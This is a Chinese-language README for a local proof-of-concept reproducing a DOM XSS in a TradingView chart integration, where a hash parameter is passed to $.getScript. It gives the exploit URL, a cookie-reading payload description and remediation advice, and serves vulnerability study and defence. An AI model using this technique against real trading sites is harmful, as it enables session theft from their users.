# TradingView DOM XSS 本地复现

本项目是对慢雾（SlowMist）TradingView XSS 漏洞报告的最小化本地复现。核心漏洞在于：页面直接从 `location.hash` 读取 `indicatorsFile` 参数，并直接交给 `$.getScript()` 动态加载，导致攻击者可控的脚本在页面上下文中执行。

利用链非常短：

```
hash 参数可控 → JSON.parse 通过 → getScript 动态加载 → 任意 JS 执行
```

---

## 目录结构

```
poc/
├── vulnerable.html   # 模拟存在漏洞的图表页入口
├── vulnerable.js     # 提炼出的关键漏洞逻辑（parseHash → JSON.parse → getScript）
├── payload.js        # 攻击者脚本的本地替身
└── simulate.js       # Node.js 模拟验证脚本
```

---

## 快速开始

### 方式一：浏览器复现

1. 启动一个本地 HTTP 服务器（避免 file:// 协议限制）：

```bash
cd poc
python -m http.server 8080
```

2. 浏览器访问以下两个 URL 对比验证：

| 场景 | URL |
|------|-----|
| 参数缺失（应该报错） | `http://localhost:8080/vulnerable.html#indicatorsFile=payload.js` |
| 完整利用链（攻击成功） | `http://localhost:8080/vulnerable.html#disabledFeatures=[]&enabledFeatures=[]&indicatorsFile=payload.js` |

**预期结果：**

- **参数缺失**：页面显示错误信息，因为 `JSON.parse(undefined)` 会抛出异常
- **完整利用链**：`payload.js` 成功执行，页面文字变为 `payload.js executed`，DOM 被修改

### 方式二：Node.js 验证（无需浏览器）

```bash
cd poc
node simulate.js
```

输出两个测试用例的 JSON 结果：

**Case 1：参数缺失**

```json
{
  "name": "missing-json-params",
  "error": "\"undefined\" is not valid JSON",
  "loadedScripts": []
}
```

**Case 2：完整利用链**

```json
{
  "name": "valid-exploit-chain",
  "error": null,
  "loadedScripts": ["payload.js"],
  "xssResult": {
    "executed": true,
    "cookie": "session=demo-session; theme=light",
    "origin": "https://demo.exchange.local"
  },
  "bodyAttributes": {
    "data-pwned": "yes"
  }
}
```

---

## POC 文件说明

### `vulnerable.js`

模拟 TradingView 集成代码中的危险逻辑：

```js
var urlParams = parseHash(location.hash);
JSON.parse(urlParams.disabledFeatures).forEach(...);
JSON.parse(urlParams.enabledFeatures).forEach(...);
$.getScript(urlParams.indicatorsFile).done(function () {});
```

关键问题：
- `disabledFeatures` 和 `enabledFeatures` 仅用于前置校验，只要它们是合法 JSON 就能通过
- `indicatorsFile` 的值被直接传给 `getScript`，没有任何白名单或校验

### `payload.js`

模拟攻击者脚本被加载后能在页面上下文中做的事情：

- 读取 `document.cookie`
- 修改 DOM（`body.setAttribute`）
- 写入全局变量 `window.__xss_result`

这说明攻击者拿到的不是一个孤立脚本沙盒，而是当前页面上下文的完整执行权限。

### `simulate.js`

在 Node.js 中模拟最小 DOM 环境，专门验证：

1. 缺少 `disabledFeatures` / `enabledFeatures` 时，触发链会提前报错
2. 三个参数齐全时，攻击者脚本会被加载并执行

---

## 为什么这个漏洞有实战价值

1. **不经过服务端模板渲染**，传统服务端 XSS 防护很难拦截
2. **参数来自 `hash`**，不一定像普通 query 那样进入后端日志
3. **触发点是第三方功能脚本加载**，业务开发容易误当成普通配置项
4. **如果漏洞页和核心业务页没有域隔离**，攻击价值会被直接放大

---

## 修复建议

1. **不要把脚本 URL 放在前端可控参数里**，更不要直接喂给 `getScript`
2. **对功能脚本做固定白名单映射**，例如 `indicator=basic` → 内部静态资源
3. **对 hash / query 的配置项做严格 schema 校验**，不合法就中断
4. **业务页和图表页做域隔离**，降低共享敏感上下文的风险
5. **补 CSP**，限制脚本来源

临时止血：直接把 `getScript(urlParams.indicatorsFile)` 改成不可控常量。

---

## 参考

- 慢雾原文：[SlowMist Knowledge-Base](https://github.com/slowmist/Knowledge-Base)
